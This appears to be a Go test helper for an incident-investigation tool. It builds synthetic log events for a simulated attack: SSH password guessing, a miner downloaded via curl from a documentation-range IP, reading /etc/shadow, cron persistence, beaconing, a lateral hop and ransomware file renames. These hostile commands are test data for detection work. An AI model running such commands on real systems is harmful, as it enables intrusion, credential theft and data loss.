package incident

import (
	"fmt"
	"testing"
	"time"

	"github.com/Vasant18/inquest/detect"
	"github.com/Vasant18/inquest/event"
	"github.com/Vasant18/inquest/graph"
)

var t0 = time.Date(2026, 3, 1, 0, 0, 0, 0, time.UTC)

var hosts = map[string][]string{"web1": {"10.0.0.11"}, "db1": {"10.0.0.12"}, "app1": {"10.0.0.13"}}

type kv = map[string]string

func h(n int) time.Duration { return time.Duration(n) * time.Hour }
func m(n int) time.Duration { return time.Duration(n) * time.Minute }
func s(n int) time.Duration { return time.Duration(n) * time.Second }

type tb struct {
	t   *testing.T
	evs []event.Event
}

func newTB(t *testing.T) *tb { return &tb{t: t} }

func (b *tb) add(at time.Duration, kind event.Kind, e event.Event) *event.Event {
	e.ID = fmt.Sprintf("e%05d", len(b.evs))
	e.Time, e.Kind = t0.Add(at), kind
	if e.Host == "" {
		e.Host = "web1"
	}
	e.Source = "test"
	b.evs = append(b.evs, e)
	return &b.evs[len(b.evs)-1]
}

// padded returns the events with two markers that make the case three days long.
func (b *tb) padded() []event.Event {
	evs := append([]event.Event(nil), b.evs...)
	for i, at := range []time.Duration{0, h(72)} {
		evs = append(evs, event.Event{ID: fmt.Sprintf("pad%d", i), Time: t0.Add(at), Kind: event.BackupSnapshot, Host: "pad", Attrs: kv{"verdict": "clean", "id": fmt.Sprintf("pad%d", i)}})
	}
	event.Sort(evs)
	return evs
}

func (b *tb) findings() []detect.Finding {
	evs := b.padded()
	return detect.Run(detect.Input{Events: evs, Graph: graph.Build(evs, hosts)})
}

func (b *tb) assemble(cfgs ...Config) (Result, []detect.Finding) {
	evs := b.padded()
	g := graph.Build(evs, hosts)
	fs := detect.Run(detect.Input{Events: evs, Graph: g})
	var cfg Config
	if len(cfgs) > 0 {
		cfg = cfgs[0]
	}
	return Assemble(Input{Events: evs, Graph: g, Findings: fs, Config: cfg}), fs
}

func (b *tb) result(cfgs ...Config) Result {
	r, _ := b.assemble(cfgs...)
	return r
}

func baseline(b *tb) {
	for d := 0; d < 3; d++ {
		b.add(h(24*d+9), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 100 + d, Attrs: kv{"service": "sshd"}})
		b.add(h(24*d+9)+m(1), event.Sudo, event.Event{AUID: "admin", User: "root", Cmd: "apt update", Outcome: "success"})
	}
	b.add(h(1), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 90})
	b.add(h(3), event.AuthOK, event.Event{User: "admin", SrcIP: "192.0.2.1", PID: 92})
	b.add(h(2), event.SessionOpen, event.Event{User: "deploy", UID: "1001", PID: 91, Attrs: kv{"service": "sshd"}})
	for i := 0; i <= 12; i++ {
		b.add(h(6*i), event.BackupSnapshot, event.Event{Attrs: kv{"id": fmt.Sprintf("web-%02d", 6*i), "verdict": "clean", "asset": "/srv"}})
		b.add(h(6*i)+m(30), event.BackupSnapshot, event.Event{Host: "db1", Attrs: kv{"id": fmt.Sprintf("db-%02d", 6*i), "verdict": "clean", "asset": "/var/lib/db"}})
	}
}

// intrusion is an attack on web1 that spreads to db1: a password guessed, a
// dropper, persistence, stolen password hashes, a beacon, a hop to db1, and
// ransomware there.
func intrusion(b *tb) {
	for i := 0; i < 12; i++ {
		b.add(h(30)+time.Duration(i)*s(10), event.AuthFail, event.Event{User: []string{"root", "admin", "deploy"}[i%3], SrcIP: "198.51.100.7", Attrs: kv{"service": "sshd"}})
	}
	b.add(h(30)+m(4), event.AuthOK, event.Event{User: "deploy", SrcIP: "198.51.100.7", PID: 1240, Attrs: kv{"service": "sshd"}})
	b.add(h(30)+m(4)+s(1), event.SessionOpen, event.Event{User: "deploy", SrcIP: "198.51.100.7", PID: 1240, AUID: "1001", Attrs: kv{"ses": "7", "service": "sshd"}})
	ses := kv{"ses": "7", "euid": "1001"}
	b.add(h(30)+m(5), event.Exec, event.Event{PID: 1300, PPID: 1240, UID: "1001", AUID: "1001", Exe: "/bin/bash", Cmd: "-bash", Attrs: ses})
	b.add(h(30)+m(6), event.Exec, event.Event{PID: 1301, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/usr/bin/curl", Cmd: "curl -o /tmp/.x/miner http://203.0.113.9/a", Attrs: ses})
	b.add(h(30)+m(6)+s(1), event.FileCreate, event.Event{PID: 1301, UID: "1001", AUID: "1001", Exe: "/usr/bin/curl", Path: "/tmp/.x/miner", Attrs: ses})
	b.add(h(30)+m(7), event.FileChmod, event.Event{PID: 1302, Path: "/tmp/.x/miner", Attrs: kv{"mode": "0755", "ses": "7"}})
	b.add(h(30)+m(8), event.Exec, event.Event{PID: 1303, PPID: 1300, UID: "1001", AUID: "1001", Exe: "/tmp/.x/miner", Cmd: "/tmp/.x/miner", Attrs: ses})
	for i := 0; i < 12; i++ {
		b.add(h(30)+m(10)+time.Duration(i)*time.Minute, event.NetConn, event.Event{PID: 1303, DstIP: "203.0.113.9", DstPort: 443, UID: "1001", AUID: "1001", Attrs: ses})
	}
	b.add(h(30)+m(25), event.Sudo, event.Event{AUID: "1001", UID: "1001", Cmd: "/bin/bash", Attrs: kv{"ses": "7"}, Outcome: "success"})
	b.add(h(30)+m(26), event.Exec, event.Event{PID: 1400, PPID: 1300, UID: "0", AUID: "1001", Exe: "/bin/bash", Cmd: "bash", Attrs: kv{"ses": "7", "euid": "0"}})
	b.add(h(30)+m(27), event.FileRead, event.Event{PID: 1401, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/cat", Path: "/etc/shadow", Attrs: kv{"ses": "7", "euid": "0"}})
	b.add(h(30)+m(27), event.Exec, event.Event{PID: 1401, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/cat", Cmd: "cat /etc/shadow", Attrs: kv{"ses": "7", "euid": "0"}})
	b.add(h(30)+m(28), event.FileWrite, event.Event{PID: 1402, PPID: 1400, UID: "0", AUID: "1001", Exe: "/bin/sh", Path: "/etc/cron.d/miner", Attrs: kv{"ses": "7", "euid": "0"}})
	// The hop.
	b.add(h(31), event.NetConn, event.Event{SrcIP: "10.0.0.11", DstIP: "10.0.0.12", DstPort: 22, Attrs: kv{"direction": "out"}})
	b.add(h(31)+s(1), event.AuthOK, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, Attrs: kv{"service": "sshd"}})
	b.add(h(31)+s(2), event.SessionOpen, event.Event{Host: "db1", User: "deploy", SrcIP: "10.0.0.11", PID: 77, AUID: "1001", Attrs: kv{"ses": "3", "service": "sshd"}})
	b.add(h(31)+m(1), event.Exec, event.Event{Host: "db1", PID: 9000, PPID: 77, UID: "1001", AUID: "1001", Exe: "/tmp/enc", Cmd: "/tmp/enc /srv/data", Attrs: kv{"ses": "3", "euid": "1001"}})
	for i := 0; i < 60; i++ {
		b.add(h(31)+m(2)+time.Duration(i)*time.Second, event.FileRename, event.Event{Host: "db1", PID: 9000, UID: "1001", AUID: "1001", Exe: "/tmp/enc",
			Path: fmt.Sprintf("/srv/data/f%03d.db", i), NewPath: fmt.Sprintf("/srv/data/f%03d.db.locked", i), Attrs: kv{"ses": "3"}})
	}
	b.add(h(31)+m(4), event.FileCreate, event.Event{Host: "db1", PID: 9000, UID: "1001", Exe: "/tmp/enc", Path: "/srv/data/HOW_TO_DECRYPT.txt", Attrs: kv{"ses": "3"}})
	// The backup system notices late, and one snapshot taken after the attack began is called clean.
	b.add(h(30)+m(30), event.BackupSnapshot, event.Event{Attrs: kv{"id": "web-late", "verdict": "clean", "asset": "/srv"}})
	b.add(h(36), event.BackupSnapshot, event.Event{Attrs: kv{"id": "web-bad", "verdict": "suspect", "asset": "/srv"}})
	b.add(h(40), event.BackupSnapshot, event.Event{Host: "db1", Attrs: kv{"id": "db-infected", "verdict": "infected", "asset": "/var/lib/db"}})
}

func buildGraph(evs []event.Event) *graph.Graph { return graph.Build(evs, hosts) }
